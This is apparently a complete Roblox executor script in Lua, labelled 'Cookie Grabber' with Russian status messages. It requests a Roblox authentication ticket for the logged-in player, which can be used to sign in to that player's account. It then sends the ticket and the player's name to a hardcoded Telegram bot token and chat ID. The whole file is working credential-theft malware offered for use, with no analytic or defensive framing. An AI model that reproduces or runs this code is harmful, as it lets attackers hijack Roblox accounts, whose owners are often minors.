--===== НАСТРОЙКИ =====--
local BOT_TOKEN = "9166739749:AAEwcLand2fAJbJjeR7VYys9us4k6cK0zCQ"
local CHAT_ID   = "7575031276"
--=====================--

local function notify(text)
    print(text)
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = "Cookie Grabber",
            Text = text,
            Duration = 5
        })
    end)
end

if not game:IsLoaded() then game.Loaded:Wait() end
local plr = game:GetService("Players").LocalPlayer

local req = nil
if type(request) == "function" then req = request
elseif type(http_request) == "function" then req = http_request
elseif type((syn or {}).request) == "function" then req = syn.request
elseif type((fluxus or {}).request) == "function" then req = fluxus.request
elseif type((http or {}).request) == "function" then req = http.request
elseif type((delta or {}).request) == "function" then req = delta.request
end

if not req then
    notify("[ОШИБКА] HTTP не найден!")
    return
end
notify("[1/4] HTTP найден ✔")

local res
local ok = pcall(function()
    res = req({
        Url = "https://auth.roblox.com/v1/authentication/generate-auth-ticket",
        Method = "POST",
        Headers = { ["RBXAuthenticationNegotiation"] = "roblox-bypass-cors" }
    })
end)

if not ok or not res then
    notify("[ОШИБКА] Запрос тикета упал")
    return
end
notify("[2/4] Ответ Roblox: " .. tostring(res.StatusCode))

if res.StatusCode ~= 200 then
    notify("[ОШИБКА] Код: " .. tostring(res.StatusCode))
    return
end

local ticket = nil
for key, value in pairs(res.Headers or {}) do
    if tostring(key):lower() == "rbx-authentication-ticket" then
        ticket = value
        break
    end
end

if not ticket or ticket == "" then
    notify("[ОШИБКА] Тикет не найден!")
    warn(game:GetService("HttpService"):JSONEncode(res.Headers or {}))
    warn(tostring(res.Body))
    return
end
notify("[3/4] Тикет получен ✔")

local HttpService = game:GetService("HttpService")
local text = "Ник: " .. plr.Name .. "\n" .. ticket
local url = ("https://api.telegram.org/bot%s/sendMessage?chat_id=%s&text=%s")
    :format(BOT_TOKEN, CHAT_ID, HttpService:UrlEncode(text))

local sent, res2 = pcall(function()
    return req({ Url = url, Method = "GET" })
end)

if sent and res2 and res2.StatusCode == 200 then
    notify("[4/4] Отправлено! Проверь Telegram ✔")
else
    notify("[ОШИБКА] Отправка не удалась")
    warn(res2 and tostring(res2.Body) or tostring(sent))
end
